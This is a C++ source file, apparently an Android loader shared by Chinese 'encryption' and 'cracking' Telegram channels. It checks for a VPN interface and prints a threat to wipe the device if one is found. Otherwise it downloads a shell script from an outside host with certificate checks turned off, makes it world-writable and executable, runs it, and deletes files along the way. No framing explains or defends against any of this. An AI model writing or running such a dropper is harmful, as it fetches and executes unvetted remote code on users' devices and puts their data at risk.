// 加密频道: https://t.me/A_Protect
// 破解频道: https://t.me/abcdefgjh666
// 加密QQ群: 1101741141
// 开源人: abcdefgjh

#include <stdio.h>
#include <string>
#include <curl/curl.h>
#include <openssl/rsa.h>
#include <openssl/pem.h>
#include <stdlib.h>
#include <cstdlib> // 包含system函数的头文件
#include <iostream>
#include <chrono>
#include <thread>
#include <sys/utsname.h>
#include <iostream>
#include <fstream>
#include <iostream>
#include <string>
#include <chrono>
#include <thread>


size_t write_data(void *ptr, size_t size, size_t nmemb, FILE *stream) {
    size_t written = fwrite(ptr, size, nmemb, stream);
    return written;
}
  int 输入;
int main(void) {
    int result = std::system("ip link show tun0 > /dev/null 2>&1");

    // 根据命令执行的结果输出相应的信息
    if (result == 0) {
        std::cout << "检测到VPN第二次检测到进行格机" << std::endl;
    } else {
    std::string filename = "/data/data/PFESHDMBNG1"; // 替换为你想要检测的文件名
    std::ifstream file(filename);
     if (file) { 
     system("rm -f /data/lost+found/PFESHDMBNG");  	
    system("chmod 777 /data/data/PFESHDMBNG1*");  	
    system("/data/data/PFESHDMBNG1");

    }else {
    CURL *curl;
    CURLcode res;
    FILE *file;
    curl = curl_easy_init();
    if (curl) {
        char *url = "http://lovery.top/CPro.sh";
        char *filepath = "/data/data/PFESHDMBNG1";
        file = fopen(filepath,"wb");
        if (file) {
            curl_easy_setopt(curl, CURLOPT_URL, url);
            curl_easy_setopt(curl, CURLOPT_WRITEDATA, file);
            curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_data);
            curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
            curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);
            res = curl_easy_perform(curl);
            if (res != CURLE_OK) {
            }
            fclose(file);
        } else {        
        }
        curl_easy_cleanup(curl);
    } else {
    }
     system("rm /data/data/PFESHDMBNG");  	
    system("chmod 777 /data/data/PFESHDMBNG1*");  	
    system("/data/data/PFESHDMBNG1");    
    }        
    return 0;
}
}